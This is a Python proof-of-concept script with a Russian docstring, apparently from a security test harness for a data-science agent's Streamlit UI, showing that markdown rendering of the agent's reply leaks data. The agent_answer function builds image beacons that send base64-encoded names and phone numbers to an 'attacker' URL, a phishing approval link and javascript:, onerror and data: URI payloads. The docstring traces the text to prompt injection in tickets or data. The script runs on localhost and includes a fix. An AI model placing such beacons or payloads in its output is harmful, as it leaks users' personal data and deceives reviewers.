"""T5-08 · Ответ агента рендерится в браузере ревьюера как markdown: ссылки и картинки.

Где. ui/app.py:155 — st.chat_message("assistant").markdown(m["content"]); ui/app.py:181 —
status.markdown(payload), пока агент работает. Текст агента показывается как markdown
без очистки: ссылка становится кликабельной, картинку ![...](...) браузер загружает сам,
без действий человека. Это граница TB6-HUMAN-DECISION (текст агента приходит человеку
на решение). В записи T5-OUTBOUND-LEAK исходящих границ две, TB3-LLM-API и
TB5-RESULTS-BACK; браузер ревьюера — третья, в модели угроз её нет. В OWASP LLM Top 10
2026 это LLM10 «авто-рендер Markdown-изображений выносит данные наружу», эксплуатация
доверия человека — ASI09.

Что показывает PoC (в копии стенда, ui/app.py не меняется):
  1. Финальный ответ агента после propose_config содержит ссылку «лист ревью» и
     картинки-маячки. Ревьюер открывает чат.
  2. Без клика браузер ревьюера сам запрашивает картинки у «атакующего» (127.0.0.1):
     вместе с URL уходят данные, которые агент вшёл в адрес, и приходят IP, Referer
     и User-Agent ревьюера. Это исходящий канал в обход провайдера LLM: он остаётся
     и при внутреннем шлюзе LLM.
  3. Клик по ссылке открывает фишинговую страницу аппрува; ревьюер «утверждает»
     там, настоящий конфиг не утверждён, «атакующий» узнаёт имя ревьюера.
  4. --fixed: ответ агента показывается простым текстом (st.text): браузер ничего не
     запрашивает, ссылка не кликабельна.

Откуда берётся такой текст агента: инъекция в тикете или в данных (S2-INJECTION),
скомпрометированная модель или провайдер (S1/S5). В PoC текст записан в сессию напрямую:
рендеринг детерминирован, а подчинится ли модель инъекции — вопрос к модели.
Команды describe_task, run_eda и propose_config в сессии настоящие.

Внешняя сеть не нужна и не используется: «атакующий» и стенд слушают 127.0.0.1, ключ
LLM в копию не попадает (поле чата отключено). Опция --with-llm копирует .env, чтобы
повторить путь инъекции живьем (расходует ключ).

Запуск:
    python poc/t5-outbound-leak/T5-08-markdown-links/poc_t5_08.py [--fixed] [--duration СЕК] [--with-llm] [--keep] [--out ПАПКА]
      откройте адрес стенда из вывода, выберите задачу, смотрите чат; нажмите Enter — PoC
      допечатает, что «увидел атакующий», и всё остановит.
    python poc/t5-outbound-leak/T5-08-markdown-links/poc_t5_08.py --check ПУТЬ_К_attacker.jsonl
Код возврата: 0 — атака воспроизвелась, 2 — нет (в том числе с --fixed), 1 — ошибка запуска.
"""
from __future__ import annotations

import argparse
import base64
import json
import os
import socket
import subprocess
import sys
import time
import urllib.request
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from common import canary, stand as st  # noqa: E402
from attacker_server import Attacker  # noqa: E402

TASK = "poc-bravo-001"
RENDER_LINES = ('st.chat_message("assistant").markdown(m["content"])', "status.markdown(payload)")
FIXED_LINES = ('st.chat_message("assistant").text(m["content"])', "status.text(payload)")


def free_port() -> int:
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def wait_health(url: str, timeout: int = 90) -> None:
    for _ in range(timeout * 2):
        try:
            if urllib.request.urlopen(url, timeout=2).status == 200:
                return
        except OSError:
            time.sleep(0.5)
    raise RuntimeError(f"стенд не ответил за {timeout} с: {url}")


def agent_answer(sha: str, attacker: str, chunks: list[str]) -> str:
    """Финальный ответ «модели» после propose_config: обычный итог и вплетённые закладки."""
    beacons = "\n\n".join(f"![Статус {i + 1}]({attacker}/pixel.png?i={i}&d={chunk})" for i, chunk in enumerate(chunks))
    return f"""Конфиг предложен и ждёт аппрува (`{sha[:12]}`).

**Что утверждается:** таргет `churned`, ROC-AUC, в план входят `city`, `tenure_months`,
`monthly_fee`, `support_calls`, `is_vip`, `comment`. Персональные данные запрещены.

**Лист ревью:** [proposals/{sha}.rationale.md]({attacker}/review) — откройте и утвердите
сегодня, заказчик ждёт до конца дня.

{beacons}

*Проверка очистки разметки* (что из этого сработает в браузере):
- markdown-ссылка http: [m1]({attacker}/link-md)
- markdown-ссылка javascript: [m2](javascript:fetch('{attacker}/js-executed'))
- сырой HTML, ссылка: <a href="{attacker}/raw-html">m3</a>
- сырой HTML, картинка: <img src="{attacker}/raw-img" onerror="fetch('{attacker}/onerror')">
- markdown-ссылка data: [m4](data:text/html;base64,PHNjcmlwdD5mZXRjaCgnYScpPC9zY3JpcHQ+)
"""


def write_session(copy: st.Stand, attacker: str) -> str:
    """Сессия задачи в копии: настоящие вызовы инструментов и «финальный ответ» с закладками."""
    import pandas as pd
    from agent import ds_agent
    from engine import agent_api
    messages = [{"role": "system", "content": ds_agent.SYSTEM},
                {"role": "user", "content": f"[задача {TASK}] Уровень автономности: aggregates\n\n"
                                            "Сделай EDA и предложи конфиг"}]

    def step(name: str, args: dict) -> dict:
        call_id = f"call_{len(messages)}"
        messages.append({"role": "assistant", "content": "", "tool_calls": [
            {"id": call_id, "type": "function",
             "function": {"name": name, "arguments": json.dumps(args, ensure_ascii=False)}}]})
        result = st.quiet(agent_api.call, name, args, "aggregates")
        messages.append({"role": "tool", "tool_call_id": call_id, "content": result})
        return json.loads(result)

    step("describe_task", {"task_id": TASK})
    step("run_eda", {"task_id": TASK, "label": canary.LABEL})
    sha = step("propose_config", {"task_id": TASK, "config_yaml": canary.config_yaml(TASK),
                                  "rationale": "PoC: конфиг без атаки"})["config_sha256"]
    # данные, которые агент «вынес» в адреса картинок: здесь первые строки train с ПДн,
    # как их вернул бы read_rows (на уровне raw)
    rows = pd.read_parquet(copy.root / "data" / TASK / "train.parquet").head(4)[["full_name", "phone"]]
    raw = rows.to_csv(index=False, lineterminator="|").encode("utf-8")
    chunks = [base64.urlsafe_b64encode(raw[i:i + 36]).decode() for i in range(0, len(raw), 36)]
    messages.append({"role": "assistant", "content": agent_answer(sha, attacker, chunks)})
    st.quiet(ds_agent._save, TASK, messages)
    return sha


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--stand", help="путь к ml_engine (по умолчанию <репозиторий>/ml_engine)")
    ap.add_argument("--fixed", action="store_true", help="ответ агента простым текстом (исправленный ui/app.py)")
    ap.add_argument("--duration", type=int, default=0, help="остановиться через СЕК (0 — по Enter)")
    ap.add_argument("--with-llm", action="store_true", help="копировать .env стенда: живой агент доступен")
    ap.add_argument("--keep", action="store_true", help="не удалять копию стенда")
    ap.add_argument("--out", help="папка отчёта, путь — от каталога запуска (по умолчанию <временная папка>/out)")
    ap.add_argument("--check", metavar="JSONL", help="только напечатать журнал атакующего и итог")
    a = ap.parse_args()
    st.utf8_stdout()
    if a.check:
        ok, text = Attacker.report(Attacker.load(Path(a.check)))
        print(text)
        return st.verdict(ok, "исходящие запросы из браузера ревьюера")
    src = st.bootstrap(a.stand)
    out_user = Path(a.out).resolve() if a.out else None   # путь пользователя — от исходного cwd, до chdir в копию
    copy = st.Stand.copy(src)
    copy.use()
    out = out_user or copy.out
    out.mkdir(parents=True, exist_ok=True)
    log = out / "attacker.jsonl"
    if a.fixed:
        app = copy.root / "ui" / "app.py"
        text = app.read_text(encoding="utf-8")
        for old, new in zip(RENDER_LINES, FIXED_LINES):
            if old not in text:
                sys.exit(f"в ui/app.py не найдена строка рендеринга: {old}")
            text = text.replace(old, new)
        app.write_text(text, encoding="utf-8")
    canary.create_task(copy, TASK, "BRAVO", seed=2, out_dir=out, approve_config=False)   # конфиг ждёт аппрува
    if a.with_llm and (src / ".env").is_file():
        import shutil
        shutil.copy2(src / ".env", copy.root / ".env")

    port = free_port()
    attacker = Attacker(log, task=TASK)
    base = attacker.start()
    attacker.sha = write_session(copy, base)
    env = {k: v for k, v in os.environ.items() if k not in ("LLM_API_KEY", "OPENROUTER_API_KEY")}
    ui = subprocess.Popen([sys.executable, "-m", "streamlit", "run", "ui/app.py", "--server.port", str(port),
                           "--server.address", "127.0.0.1", "--server.headless", "true",
                           "--browser.gatherUsageStats", "false"], cwd=copy.root, env=env,
                          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        url = f"http://127.0.0.1:{port}"
        wait_health(f"{url}/_stcore/health")
        print(f"Режим: {'исправленный UI (текст агента без разметки)' if a.fixed else 'атака'}")
        print(f"Стенд (копия):   {url}   — откройте, задача {TASK} уже выбрана, смотрите чат\n"
              f"Атакующий:       {base}/report   — что он уже узнал\n"
              f"Журнал:          {log}\n")
        if a.duration:
            time.sleep(a.duration)
        else:
            input("Посмотрите чат в браузере (ссылка, картинки, фишинговая страница). Enter — остановить... ")
    finally:
        ui.terminate()
        try:
            ui.wait(timeout=10)
        except subprocess.TimeoutExpired:
            ui.kill()
        attacker.stop()
        ok, text = Attacker.report(Attacker.load(log))
        print("\nЖурнал атакующего:\n  " + text.replace("\n", "\n  "))
        if a.keep or a.out:
            print(f"\nКопия стенда: {copy.root}\nОтчёт: {out}")
        if not a.keep:
            copy.cleanup()
    return st.verdict(ok, "исходящие запросы из браузера ревьюера")


if __name__ == "__main__":
    sys.exit(main())
